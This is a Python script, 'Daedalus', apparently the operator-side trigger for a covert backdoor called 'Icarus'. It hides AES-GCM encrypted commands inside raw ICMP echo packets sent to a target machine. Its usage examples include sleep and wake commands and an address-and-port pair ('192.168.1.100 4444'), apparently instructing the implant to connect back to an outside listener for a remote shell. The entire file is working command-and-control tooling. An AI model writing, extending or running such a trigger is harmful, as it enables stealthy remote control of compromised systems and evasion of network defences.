#!/usr/bin/env python3
"""
Daedalus — Icarus ICMP trigger (Phase 1)

Sends an AES-256-GCM encrypted command inside an ICMP Echo Request.

Usage:
    sudo python3 daedalus.py <target> <command> -k <key>

Examples:
    sudo python3 daedalus.py 192.168.1.10 "sleep 300" -k wA@2mC!dq
    sudo python3 daedalus.py 192.168.1.10 wake -k wA@2mC!dq
    sudo python3 daedalus.py 192.168.1.10 "192.168.1.100 4444" -k wA@2mC!dq
"""

import argparse
import os
import secrets
import socket
import struct
import sys

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend

KDF_ITERATIONS = 600000

def derive_key(password: str, salt: bytes) -> bytes:
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=KDF_ITERATIONS,
        backend=default_backend(),
    )
    return kdf.derive(password.encode())

def aes_gcm_encrypt(plaintext: bytes, password: str) -> bytes:
    salt = secrets.token_bytes(16)
    key = derive_key(password, salt)
    iv = secrets.token_bytes(12)
    enc = Cipher(algorithms.AES(key), modes.GCM(iv), backend=default_backend()).encryptor()
    ct = enc.update(plaintext) + enc.finalize()
    return salt + iv + ct + enc.tag

def icmp_checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b'\x00'
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i + 1] << 8) + data[i]
        s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return ~s & 0xFFFF

def build_icmp(payload: bytes) -> bytes:
    pkt_id = os.getpid() & 0xFFFF
    hdr = struct.pack("!BBHHH", 8, 0, 0, pkt_id, 1)
    chk = icmp_checksum(hdr + payload)
    hdr = struct.pack("!BBHHH", 8, 0, socket.htons(chk), pkt_id, 1)
    return hdr + payload

def send(target: str, packet: bytes) -> None:
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    except PermissionError:
        print("[-] Need root for raw ICMP socket.", file=sys.stderr)
        sys.exit(1)
    sock.sendto(packet, (target, 0))
    sock.close()
    print(f"[+] Sent to {target}")

def main() -> None:
    ap = argparse.ArgumentParser(description="Daedalus — Icarus ICMP trigger")
    ap.add_argument("target", help="Target IP")
    ap.add_argument("command", help='Command string (e.g. "sleep 300", "wake")')
    ap.add_argument("-k", "--key", required=True, help="Pre-shared key")
    args = ap.parse_args()

    plaintext = f"{args.key} {args.command}".encode()
    encrypted = aes_gcm_encrypt(plaintext, args.key)
    packet = build_icmp(encrypted)
    send(args.target, packet)

if __name__ == "__main__":
    main()
